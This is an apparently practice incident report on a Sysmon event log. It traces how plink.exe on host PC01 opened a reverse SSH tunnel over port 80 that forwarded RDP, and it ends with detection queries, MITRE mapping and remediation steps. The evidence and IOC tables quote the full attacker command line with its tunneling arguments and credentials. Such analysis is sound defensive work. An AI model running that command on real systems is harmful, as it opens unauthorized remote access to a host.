# EVTX File Analysis

**Analyst:** ExiaSec  
**Date (UTC):** 2025-10-21 13:04:27  
**Host(s) inspected:** PC01\IEUser (10.0.2.17) 

## 🧠 1. Executive Summary  
On 2019-02-16 between **10:02:21 and 10:04:05 UTC**, host `PC01 (10.0.2.17)` executed **plink.exe** from the desktop of user `IEUser`.  
The tool created a **reverse SSH tunnel** to `10.0.2.18:80` and forwarded local **RDP traffic (127.0.0.x:3389)** through the tunnel, enabling unauthorized remote access.  
Evidence was confirmed in **Sysmon Event IDs 1 and 3**.  
**Immediate isolation and credential resets are recommended.**

---

## 🎯 2. Scope & Objectives  
**Scope:**  
- `DE_sysmon-3-rdp-tun.evtx`   

**Objective:**  
Determine whether the Sysmon log represents confirmed malicious activity, identify impacted hosts/accounts, and collect supporting evidence for remediation.

---

## 🔍 3. Findings  

### 🧩 Summary  
Sysmon logs show user `IEUser` executed **plink.exe** with parameters establishing an SSH tunnel over TCP/80 to `10.0.2.18`.  
Subsequent **Event ID 3** entries reveal local loopback connections (`127.0.0.1 → 127.0.0.2 :3389`) consistent with RDP forwarding.  
This activity represents unauthorized remote-access tunneling.  
(MITRE: **T1572**, **T1071.001**)

---

### 🧾 Evidence Table  

| # | Host / IP | User | Time (UTC) | EventID / Type | Key Excerpt or Value |
|:-:|------------|------|-------------|----------------|----------------------|
| 1 | PC01\IEUser / 10.0.2.17 | IEUser | 2019-02-16 10:02:21 | Sysmon ID 1 (Process Create) | `plink.exe 10.0.2.18 -P 80 -C -R 127.0.0.3:4444:127.0.0.2:3389 -l test -pw test` |
| 2 | PC01\IEUser / 10.0.2.17 | IEUser | 2019-02-16 10:02:22 | Sysmon ID 3 (Network Connect) | Outbound to C2 `10.0.2.18:80` |
| 3 | PC01\IEUser / 10.0.2.17 | IEUser | 2019-02-16 10:02:22 | Sysmon ID 3 (Network Connect) | Loopback `127.0.0.1 → 127.0.0.2:3389 (RDP forwarded)` |
| 4 | PC01\IEUser / 10.0.2.17 | IEUser | 2019-02-16 10:04:05 | Sysmon ID 3 (Network Connect) | Continued RDP activity confirming session |


<img width="1357" height="262" alt="image" src="https://github.com/user-attachments/assets/ab3fb812-fe3e-4807-846f-5c28f24e7c4a" />
<img width="558" height="539" alt="image" src="https://github.com/user-attachments/assets/dd097a8e-ba0d-4d71-9a51-104bb99e7e36" />
<img width="788" height="358" alt="image" src="https://github.com/user-attachments/assets/9e2874c5-4c18-4d0f-b226-9caec1534292" />
<img width="468" height="876" alt="image" src="https://github.com/user-attachments/assets/20883057-e6f4-4cc4-ad55-e569c2a3e3e1" />




---

### 💬 Assessment & Impact  
The external system `10.0.2.18` acted as a **command-and-control (C2)** endpoint, enabling **RDP access** through an SSH tunnel over port 80.  
This activity confirms malicious remote-access behavior, allowing potential **lateral movement** and **data exfiltration** within the environment.  

**Confidence:** High — Process Create + Network Connect + RDP activity correlate by timestamp and PID.  

---

### 🧩 Recommended Actions  
1. **Isolate** `PC01\IEUser` from the network immediately (or block `10.0.2.18` at the perimeter).  
2. **Terminate** tunneling process (PID 2312) and collect volatile memory (if policy allows).  
3. **Reset credentials** for `IEUser` and review administrative privileges.  
4. **Hunt across the environment** for similar activity
5. **Review firewall/proxy logs** for repeated connections to `10.0.2.18`.

---

## 🧱 4. Indicators of Compromise (IOCs)

| Type | Indicator | Description |
|------|------------|--------------|
| 🖥️ Host | PC01 (10.0.2.17) | Victim endpoint |
| 👤 User | IEUser | Executed malicious process |
| 💾 File Path | `C:\Users\IEUser\Desktop\plink.exe` | Tunneling tool |
| ⚙️ PID | 2312 | Associated with plink process |
| 🌐 C2 IP | 10.0.2.18 | External SSH endpoint |
| 🔌 Ports | 80 (HTTP for SSH tunnel), 3389 (RDP forwarded) | Communication channels |
| 🧮 CommandLine | `plink.exe 10.0.2.18 -P 80 -C -R 127.0.0.3:4444:127.0.0.2:3389 -l test -pw test` | Full execution string |

---

## 🧩 5. Root Cause & Detection Gaps  

**Root Cause:**  
`IEUser` manually (or via script) executed `plink.exe`, creating an unauthorized reverse RDP tunnel.  

**Detection Gaps:**  
- No EDR or Sysmon alert for plink.exe creation.  
- No outbound SSH/port 80 egress restriction.  
- Lack of correlation rule for local RDP sessions initiated by loopback addresses.

---

## 🛡️ 6. Remediation & Mitigation  

1. Isolate host and block IP `10.0.2.18`.  
2. Terminate process and capture volatile evidence.  
3. Reset user credentials and enforce MFA.  
4. Restrict outbound SSH/port 22 and 80 from non-admin endpoints.  
5. Implement Sysmon detection
6. Add network signatures (Snort/Suricata) for SSH tunneling over HTTP.  
7. Reimage system if persistence or privilege escalation artifacts exist.  

---

## 🧠 7. MITRE ATT&CK Mapping  

| Technique | Description |
|------------|-------------|
| **T1572** | Protocol Tunneling |
| **T1071.001** | Application Layer Protocol – Web |
| **T1021.001** | Remote Services – RDP |

---

## 💻 8. Commands & Queries Executed  

### 🪟 PowerShell
```powershell
# Process creation (plink.exe)
Get-WinEvent -Path "C:\Users\exia\Desktop\EVTX_Practice\EVTX-ATTACK-SAMPLES-master\Command and Control\DE_sysmon-3-rdp-tun.evtx" |
Where-Object {
   $_.Id -eq 1 -and
   $_.Message -match "plink.exe" -and
   $_.Message -match "ProcessId: 2312"
} |
Format-List TimeCreated, Id, Message

# Network connections for same PID
Get-WinEvent -Path "C:\Users\exia\Desktop\EVTX_Practice\EVTX-ATTACK-SAMPLES-master\Command and Control\DE_sysmon-3-rdp-tun.evtx" |
Where-Object {
   $_.Id -eq 3 -and
   $_.Message -match "plink.exe" -and
   $_.Message -match "ProcessId: 2312"
} |
Format-List TimeCreated, Id, Message
```

---

## 9. Conclusion

The evidence confirms unauthorized remote desktop tunneling via plink.exe, correlating process creation, network connections, and RDP activity.
This incident represents a confirmed compromise with high confidence.
Immediate containment, credential resets, and network blocking are strongly advised.
